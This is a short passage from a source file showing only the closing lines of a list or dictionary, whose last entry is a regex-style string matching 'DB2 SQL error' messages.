        r"DB2 SQL error"
    ]
}
